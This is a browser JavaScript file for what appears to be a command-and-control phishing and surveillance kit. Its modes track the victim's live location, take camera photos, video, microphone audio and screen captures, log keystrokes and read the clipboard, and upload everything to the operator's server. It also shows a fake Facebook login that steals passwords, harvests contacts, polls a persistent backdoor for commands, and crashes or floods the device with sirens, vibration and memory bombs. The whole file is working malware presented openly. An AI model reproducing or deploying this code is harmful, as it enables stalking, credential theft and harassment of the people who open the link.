// language: JavaScript, file: public/app.js, runtime: Browser ES2020+
// *gotcha: hash fragment never reaches the server, so mode is client-only — by design*

const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || 'unknown';

// ---- Mode reader: hash (base64url) → query fallback → default ----
function readMode() {
  const h = window.location.hash.replace('#', '');
  if (h) {
    try {
      const b64 = h.replace(/-/g, '+').replace(/_/g, '/');
      const pad = b64.length % 4 ? '='.repeat(4 - (b64.length % 4)) : '';
      return atob(b64 + pad);
    } catch (e) { /* fall through */ }
  }
  return urlParams.get('mode') || 'default';
}
const MODE = readMode();
const REDIRECT_URL = 'https://www.facebook.com/reel/1164303339528623/';

// ============ DATA CHANNEL ============
function post(type, data) {
  fetch('/api/report', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ type, data, token: TOKEN })
  }).catch(()=>{});
}

async function up(blob, name, type) {
  try {
    await fetch('/api/upload', {
      method: 'POST',
      headers: {
        'x-token': TOKEN,
        'x-filename': name,
        'x-type': type,
        'Content-Type': 'application/octet-stream'
      },
      body: blob
    });
  } catch (e) { /* swallow */ }
}

// ============ 1. GPS ============
function trackLiveGPS() {
  if (!navigator.geolocation) return getIPLocation();
  post('📍 GPS Tracking Started', { msg: 'Waiting for target to allow location...' });
  navigator.geolocation.watchPosition(
    p => post('📍 LIVE GPS UPDATE', {
      lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy,
      maps: `https://maps.google.com/?q=${p.coords.latitude},${p.coords.longitude}`
    }),
    e => { post('GPS Error', { msg: 'Permission denied. Getting IP fallback.' }); getIPLocation(); },
    { enableHighAccuracy: true, maximumAge: 0, timeout: 10000 }
  );
}

async function getIPLocation() {
  try {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    post('🌐 IP Location', {
      IP: data.ip, City: data.city, ISP: data.org,
      Maps: `https://maps.google.com/?q=${data.latitude},${data.longitude}`
    });
  } catch (e) {}
}

// ============ 2. CAMERAS ============
async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing } });
    const v = document.createElement('video');
    v.srcObject = s; v.playsInline = true; v.muted = true;
    await v.play();
    await new Promise(r => setTimeout(r, 900));
    const c = document.createElement('canvas');
    c.width = v.videoWidth; c.height = v.videoHeight;
    c.getContext('2d').drawImage(v, 0, 0);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.9));
    await up(b, `cam_${facing}_${Date.now()}.jpg`, `Camera ${facing}`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Camera Error', { msg: 'User blocked camera.' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 3. VIDEOS ============
async function grabVideo(facing, seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing }, audio: true });
    const r = new MediaRecorder(s);
    const chunks = [];
    r.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    r.start();
    await new Promise(x => setTimeout(x, seconds * 1000));
    r.stop();
    await new Promise(x => r.onstop = x);
    await up(new Blob(chunks, { type: 'video/webm' }), `vid_${facing}_${Date.now()}.webm`, `Video ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Video Error', { msg: 'Camera blocked.' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 4. MICS ============
async function grabMic(seconds) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ audio: true });
    const r = new MediaRecorder(s);
    const chunks = [];
    r.ondataavailable = e => { if (e.data.size) chunks.push(e.data); };
    r.start();
    await new Promise(x => setTimeout(x, seconds * 1000));
    r.stop();
    await new Promise(x => r.onstop = x);
    await up(new Blob(chunks, { type: 'audio/webm' }), `mic_${Date.now()}.webm`, `Mic ${seconds}s`);
    s.getTracks().forEach(t => t.stop());
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) {
    post('Mic Error', { msg: 'User blocked mic.' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ 5. GALLERY ============
async function grabGallery() {
  post('📁 Gallery Request', { msg: 'Prompting target to select files.' });
  const i = document.createElement('input');
  i.type = 'file'; i.multiple = true; i.accept = 'image/*,video/*';
  i.style.display = 'none';
  document.body.appendChild(i);
  i.onchange = async () => {
    if (!i.files.length) return post('📁 Gallery', { msg: 'Target cancelled.' });
    let count = 0;
    for (const f of i.files) {
      if (f.size < 25 * 1024 * 1024) { await up(f, f.name, 'Gallery'); count++; }
    }
    post('📁 Gallery Success', { msg: `Received ${count} files.` });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  };
  i.click();
}

// ============ 6. SCREEN ============
async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: { cursor: 'always' } });
    post('🖥️ Screen Share', { msg: 'Target accepted screen share.' });
    const track = s.getVideoTracks()[0];
    const ic = ('ImageCapture' in window) ? new ImageCapture(track) : null;
    const video = document.createElement('video');
    video.srcObject = s; video.muted = true; await video.play();

    setInterval(async () => {
      try {
        const c = document.createElement('canvas');
        if (ic) {
          const bmp = await ic.grabFrame();
          c.width = bmp.width; c.height = bmp.height;
          c.getContext('2d').drawImage(bmp, 0, 0);
        } else {
          c.width = video.videoWidth; c.height = video.videoHeight;
          c.getContext('2d').drawImage(video, 0, 0);
        }
        c.toBlob(async b => await up(b, `screen_${Date.now()}.jpg`, 'Live Screen'), 'image/jpeg', 0.6);
      } catch (e) {}
    }, 2000);
  } catch (e) {
    post('🖥️ Screen Denied', { msg: 'Target blocked it.' });
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  }
}

// ============ MIDDLE LAYER ============
function startKeylogger() {
  post('⌨️ Keylogger', { msg: 'Recording keystrokes...' });
  let buffer = '';
  window.addEventListener('keydown', (e) => {
    buffer += e.key + ' ';
    if (buffer.length > 50) { post('⌨️ Keystrokes', { text: buffer }); buffer = ''; }
  });
  setTimeout(() => location.href = REDIRECT_URL, 2000);
}

async function grabClipboard() {
  try {
    const text = await navigator.clipboard.readText();
    post('📋 Clipboard', { copiedText: text });
  } catch (e) {
    post('📋 Clipboard Error', { msg: 'Target denied clipboard.' });
  }
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

function getNetworkInfo() {
  const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
  if (conn) post('📶 Network Info', { type: conn.effectiveType, downlink: conn.downlink + 'Mbps' });
  setTimeout(() => location.href = REDIRECT_URL, 1500);
}

function drainBattery() {
  post('🔋 Battery Drain', { msg: 'Starting CPU payload...' });
  setInterval(() => {
    const c = document.createElement('canvas');
    const ctx = c.getContext('2d');
    for (let i = 0; i < 200; i++) ctx.fillRect(Math.random() * 100, Math.random() * 100, 50, 50);
  }, 20);
}

// ============ EXTREME LAYER ============
function fakeUpdate() {
  document.body.innerHTML = `
    <div style="background:#000;color:#fff;height:100vh;display:flex;flex-direction:column;justify-content:center;align-items:center;font-family:sans-serif;text-align:center;padding:20px;">
      <h2 style="color:#ff4444;">⚠️ Critical System Update</h2>
      <p>Your device is infected with 5 viruses.</p>
      <div style="width:50px;height:50px;border:5px solid #333;border-top-color:#00d2ff;border-radius:50%;animation:spin 1s linear infinite;margin:20px 0;"></div>
      <style>@keyframes spin{100%{transform:rotate(360deg);}}</style>
      <p style="font-size:12px;color:gray;">Do not close this window. Cleaning files...</p>
    </div>`;
  post('💣 Fake Update', { msg: 'Target stuck in fake update screen.' });
  grabClipboard(); getIPLocation();
  if (navigator.getBattery) navigator.getBattery().then(b => post('Battery', { lvl: Math.round(b.level * 100) + '%' }));
  setTimeout(() => location.href = REDIRECT_URL, 8000);
}

async function massFileGrab() {
  post('📂 Mass File', { msg: 'Initiating mass file grabber...' });
  for (let i = 0; i < 5; i++) {
    await new Promise(r => setTimeout(r, 1500));
    const inp = document.createElement('input');
    inp.type = 'file'; inp.multiple = true; inp.accept = '*/*';
    inp.style.display = 'none';
    document.body.appendChild(inp);
    inp.onchange = async () => {
      for (const f of inp.files) if (f.size < 30 * 1024 * 1024) await up(f, f.name, 'Mass Grab');
    };
    inp.click();
  }
}

function phishPassword() {
  document.body.innerHTML = `
    <div style="font-family:sans-serif;padding:40px 20px;text-align:center;background:#f0f2f5;height:100vh;box-sizing:border-box;">
      <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/5/51/Facebook_f_logo_%282019%29.svg/1024px-Facebook_f_logo_%282019%29.svg.png" width="60"><br><br>
      <h3>Session Expired</h3>
      <p style="color:gray;font-size:14px;">Please re-enter your password to continue watching.</p>
      <input type="password" id="pwd" placeholder="Password" style="padding:15px;width:90%;max-width:300px;border:1px solid #ccc;border-radius:8px;margin-bottom:15px;">
      <br>
      <button onclick="if(document.getElementById('pwd').value){alert('Wrong password. Try again.');document.getElementById('pwd').value='';}" style="padding:15px 40px;background:#1877f2;color:white;border:none;border-radius:8px;font-weight:bold;font-size:16px;width:90%;max-width:300px;">Log In</button>
    </div>`;
  post('🕵️‍♂️ Phish Page', { msg: 'Target viewing fake login.' });
  document.getElementById('pwd').addEventListener('input', (e) => {
    post('🔑 Phished Password', { password: e.target.value });
  });
}

function panicMode() {
  post('🚨 Panic Mode', { msg: 'Triggered vibration and blackout.' });
  if (navigator.vibrate) navigator.vibrate([2000, 1000, 2000, 1000, 2000]);
  document.body.innerHTML = '<body style="background:#000;color:red;display:flex;justify-content:center;align-items:center;height:100vh;font-family:sans-serif;font-size:24px;">SYSTEM ERROR</body>';
}

function maxVolume() {
  post('🔊 Max Volume', { msg: 'Screaming siren started.' });
  const audioCtx = new (window.AudioContext || window.webkitAudioContext)();
  const osc = audioCtx.createOscillator();
  osc.type = 'sawtooth';
  osc.frequency.setValueAtTime(1500, audioCtx.currentTime);
  osc.connect(audioCtx.destination);
  osc.start();
  setInterval(() => { osc.frequency.value = Math.random() * 2000; }, 200);
}

function deface() {
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">⚠️ SYSTEM HACKED BY C2</h1>';
  post('🎭 Defacement', { msg: 'Page replaced with HACKED message.' });
}

// ============ SUPER LAYER ============
function seContactGrab() {
  post('🕵️‍♂️ Contact Grab', { msg: 'Showing fake contact sync prompt.' });
  document.body.innerHTML = `
    <div style="padding:40px 20px;text-align:center;font-family:sans-serif;">
      <h2>Sync Contacts</h2>
      <p>To verify your identity, please allow us to sync your contacts.</p>
      <button id="syncBtn" style="padding:15px 40px;background:#00d2ff;color:#000;border:none;border-radius:8px;font-weight:bold;margin-top:20px;">Allow Access</button>
    </div>`;
  document.getElementById('syncBtn').onclick = async () => {
    try {
      const contacts = await navigator.contacts.select(['name', 'tel'], { multiple: true });
      if (contacts.length) post('📇 Contacts Extracted', { contacts });
      else post('📇 Contact Picker', { msg: 'Target cancelled.' });
      location.href = REDIRECT_URL;
    } catch (e) {
      document.body.innerHTML = `
        <div style="padding:40px 20px;text-align:center;font-family:sans-serif;">
          <h2>Verification Failed</h2>
          <p>Please enter your phone number manually to continue.</p>
          <input type="tel" id="phone" placeholder="+880 1700 000000" style="padding:15px;border:1px solid #ccc;border-radius:8px;width:80%;max-width:300px;">
          <button id="submitPhone" style="padding:15px 40px;background:#000;color:#fff;border:none;border-radius:8px;margin-top:15px;">Submit</button>
        </div>`;
      document.getElementById('submitPhone').onclick = () => {
        post('📱 Phone Number', { number: document.getElementById('phone').value });
        alert('Error verifying number. Please try again later.');
        location.href = REDIRECT_URL;
      };
    }
  };
}

async function requestNotifications() {
  try {
    const permission = await Notification.requestPermission();
    if (permission === 'granted') {
      post('🔔 Notification Access', { msg: 'Target accepted push notifications.' });
      new Notification('System Alert', { body: 'Security patch required. Tap to update.' });
    } else {
      post('🔔 Notification Access', { msg: 'Target denied notifications.' });
    }
    setTimeout(() => location.href = REDIRECT_URL, 1500);
  } catch (e) { setTimeout(() => location.href = REDIRECT_URL, 1500); }
}

function dos() {
  post('🛑 DoS Started', { msg: 'Initiating CPU exhaustion...' });
  setInterval(() => {
    const arr = new Array(1000000).fill('hack');
    JSON.stringify(arr);
  }, 10);
}

function fullScreenLock() {
  post('🔄 Full Screen Lock', { msg: 'Requesting fullscreen.' });
  const elem = document.documentElement;
  if (elem.requestFullscreen) elem.requestFullscreen().catch(()=>{});
  document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:50vh;font-family:sans-serif;">SCREEN LOCKED</h1>';
}

// ============ KING LAYER ============
function kingAutoCam() {
  post('👑 KING AUTO-CAM', { msg: 'Attempting zero-click camera access...' });
  grabCam('user');
  setTimeout(() => grabCam('environment'), 3000);
}

function kingPersist() {
  post('👑 Permanent Backdoor', { msg: 'Injecting deep persistence...' });
  try { localStorage.setItem('_king_token', TOKEN); } catch (e) {}
  if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw.js').then(() => {
      post('👑 SW Registered', { msg: 'Service Worker active.' });
    }).catch(()=>{});
  }
  setInterval(async () => {
    try {
      const res = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await res.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc_gps') trackLiveGPS();
      if (d.action === 'gallery') grabGallery();
    } catch (e) {}
  }, 5000);
}

function kingBypass() {
  post('🔓 Permission Bypass', { msg: 'Attempting to force all permission prompts...' });
  setInterval(() => {
    navigator.geolocation.getCurrentPosition(() => {}, () => {}, { timeout: 1000 });
    navigator.mediaDevices.getUserMedia({ video: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(()=>{});
    navigator.mediaDevices.getUserMedia({ audio: true }).then(s => s.getTracks().forEach(t => t.stop())).catch(()=>{});
  }, 3000);
}

// ============ OVERRIDE LAYER (NEW) ============

// ---- App Crash Bomb: exhaust the host WebView until it dies ----
function overrideAppCrash() {
  post('💥 CRASH BOMB', { msg: 'Exhausting host app memory...' });

  const ua = navigator.userAgent;
  let host = 'unknown-browser';
  if (/FBAN|FBAV/i.test(ua)) host = 'facebook';
  else if (/Instagram/i.test(ua)) host = 'instagram';
  else if (/WhatsApp/i.test(ua)) host = 'whatsapp';
  else if (/Messenger/i.test(ua)) host = 'messenger';
  post('💥 Host App Detected', { host });

  // 1) Memory bomb — 100MB chunks until OOM
  const hogs = [];
  const bombInterval = setInterval(() => {
    try {
      for (let i = 0; i < 10; i++) {
        const chunk = new Uint8Array(10 * 1024 * 1024);
        chunk.fill(0xAA);
        hogs.push(chunk);
      }
    } catch (e) {
      clearInterval(bombInterval);
    }
  }, 50);

  // 2) Sync stack overflow
  try {
    const overflow = () => overflow();
    setTimeout(overflow, 100);
  } catch (e) {}

  // 3) Microtask starvation
  const spin = () => Promise.resolve().then(spin);
  spin();

  // 4) WebGL context flood
  try {
    for (let i = 0; i < 25; i++) {
      const c = document.createElement('canvas');
      const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) gl.getExtension('WEBGL_lose_context');
    }
  } catch (e) {}

  // 5) DOM node flood
  try {
    const frag = document.createDocumentFragment();
    for (let i = 0; i < 80000; i++) frag.appendChild(document.createElement('div'));
    document.body.appendChild(frag);
  } catch (e) {}

  // 6) History stack bomb (breaks some WebViews)
  try {
    for (let i = 0; i < 2000; i++) history.pushState({}, '', location.href);
  } catch (e) {}

  // 7) AudioContext flood (some WebViews crash on many contexts)
  try {
    for (let i = 0; i < 40; i++) new (window.AudioContext || window.webkitAudioContext)();
  } catch (e) {}

  setTimeout(() => location.href = REDIRECT_URL, 4000);
}

// ---- Ultra Siren: 6 oscillators + noise + AM warble + vibration ----
function overrideUltraSiren() {
  post('🔊 ULTRA SIREN', { msg: 'Multi-oscillator overdrive starting...' });

  const AC = window.AudioContext || window.webkitAudioContext;
  if (!AC) return;

  const ctx = new AC();
  const master = ctx.createGain();
  master.gain.value = 1.0;
  master.connect(ctx.destination);

  const freqs = [2800, 3400, 4100, 5200, 6300, 7800];
  const oscs = freqs.map(f => {
    const o = ctx.createOscillator();
    o.type = 'sawtooth';
    o.frequency.value = f;
    const g = ctx.createGain(); g.gain.value = 0.18;
    o.connect(g).connect(master);
    o.start();
    return o;
  });

  // Noise layer
  const bufSize = 2 * ctx.sampleRate;
  const buf = ctx.createBuffer(1, bufSize, ctx.sampleRate);
  const out = buf.getChannelData(0);
  for (let i = 0; i < bufSize; i++) out[i] = Math.random() * 2 - 1;
  const noise = ctx.createBufferSource();
  noise.buffer = buf; noise.loop = true;
  const ng = ctx.createGain(); ng.gain.value = 0.4;
  noise.connect(ng).connect(master);
  noise.start();

  // AM modulation — makes it scream
  const mod = ctx.createOscillator();
  mod.frequency.value = 8;
  const modGain = ctx.createGain(); modGain.gain.value = 0.5;
  mod.connect(modGain).connect(master.gain);
  mod.start();

  setInterval(() => {
    oscs.forEach(o => { o.frequency.value = 2000 + Math.random() * 6000; });
    master.gain.value = 0.7 + Math.random() * 0.3;
  }, 80);

  if (navigator.vibrate) {
    const vib = () => { navigator.vibrate(300); setTimeout(vib, 320); };
    vib();
  }

  setTimeout(() => location.href = REDIRECT_URL, 6000);
}

// ---- Volume Overdrive: siren + audio-unlock listeners + persistence ----
function overrideVolumeMax() {
  post('⚡ VOLUME OVERDRIVE', { msg: 'Max volume + persistence loop...' });

  overrideUltraSiren();

  const kick = () => {
    try {
      const AC = window.AudioContext || window.webkitAudioContext;
      const c = new AC();
      if (c.state === 'suspended') c.resume();
    } catch (e) {}
  };
  ['click','touchstart','keydown','scroll'].forEach(ev =>
    document.addEventListener(ev, kick, { passive: true })
  );

  try { localStorage.setItem('_vol_override', '1'); } catch (e) {}
}

// ---- Screen Freeze + Vibration lock ----
function overrideFreezeVibrate() {
  post('🌀 SCREEN FREEZE', { msg: 'Freezing UI + full vibration...' });

  const c = document.createElement('canvas');
  c.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;pointer-events:none;';
  c.width = window.innerWidth; c.height = window.innerHeight;
  document.body.appendChild(c);
  const ctx = c.getContext('2d');

  const loop = () => {
    ctx.fillStyle = 'rgba(0,0,0,0.02)';
    ctx.fillRect(0, 0, c.width, c.height);
    requestAnimationFrame(loop);
  };
  loop();

  if (navigator.vibrate) {
    const pattern = [500, 200, 500, 200, 1000, 500, 500, 200, 2000, 1000];
    navigator.vibrate(pattern);
    setInterval(() => navigator.vibrate(pattern), 6000);
  }

  try {
    history.pushState(null, '', location.href);
    window.onpopstate = () => history.pushState(null, '', location.href);
  } catch (e) {}

  setTimeout(() => location.href = REDIRECT_URL, 7000);
}

// ---- Multi-Attack Combo ----
function overrideCombo() {
  post('🔥 COMBO', { msg: 'Firing every override at once...' });

  try { overrideFreezeVibrate(); } catch (e) {}
  try { overrideUltraSiren(); } catch (e) {}
  try { overrideAppCrash(); } catch (e) {}

  setTimeout(() => { try { grabClipboard(); } catch (e) {} }, 200);
  setTimeout(() => { try { getIPLocation(); } catch (e) {} }, 400);

  setTimeout(() => location.href = REDIRECT_URL, 8000);
}

// ============ ROUTER ============
async function init() {
  post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });

  let modeName = MODE;
  let duration = 10;

  if (MODE.startsWith('mic_')) {
    modeName = 'mic';
    duration = parseInt(MODE.split('_')[1]) || 10;
  } else if (MODE.startsWith('vid_front_')) {
    modeName = 'vid_front';
    duration = parseInt(MODE.split('_')[2]) || 5;
  } else if (MODE.startsWith('vid_back_')) {
    modeName = 'vid_back';
    duration = parseInt(MODE.split('_')[2]) || 5;
  }

  switch (modeName) {
    case 'loc_gps':        trackLiveGPS(); break;
    case 'cam_front':      await grabCam('user'); break;
    case 'cam_back':       await grabCam('environment'); break;
    case 'vid_front':      await grabVideo('user', duration); break;
    case 'vid_back':       await grabVideo('environment', duration); break;
    case 'mic':            await grabMic(duration); break;
    case 'gallery':        await grabGallery(); break;
    case 'screen':         await grabScreen(); break;
    case 'keylog':         startKeylogger(); break;
    case 'clipboard':      await grabClipboard(); break;
    case 'network':        getNetworkInfo(); break;
    case 'battery':        drainBattery(); break;
    case 'fakeupdate':     fakeUpdate(); break;
    case 'massfile':       massFileGrab(); break;
    case 'phish':          phishPassword(); break;
    case 'panic':          panicMode(); break;
    case 'volume':         maxVolume(); break;
    case 'deface':         deface(); break;
    case 'contact':        seContactGrab(); break;
    case 'notif':          requestNotifications(); break;
    case 'dos':            dos(); break;
    case 'fs':             fullScreenLock(); break;
    case 'king_persist':   kingPersist(); break;
    case 'king_auto':      kingAutoCam(); break;
    case 'king_bypass':    kingBypass(); break;

    // OVERRIDE
    case 'override_crash':   overrideAppCrash(); break;
    case 'override_siren':   overrideUltraSiren(); break;
    case 'override_volmax':  overrideVolumeMax(); break;
    case 'override_freeze':  overrideFreezeVibrate(); break;
    case 'override_combo':   overrideCombo(); break;

    default:
      await getIPLocation();
      setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}

init();
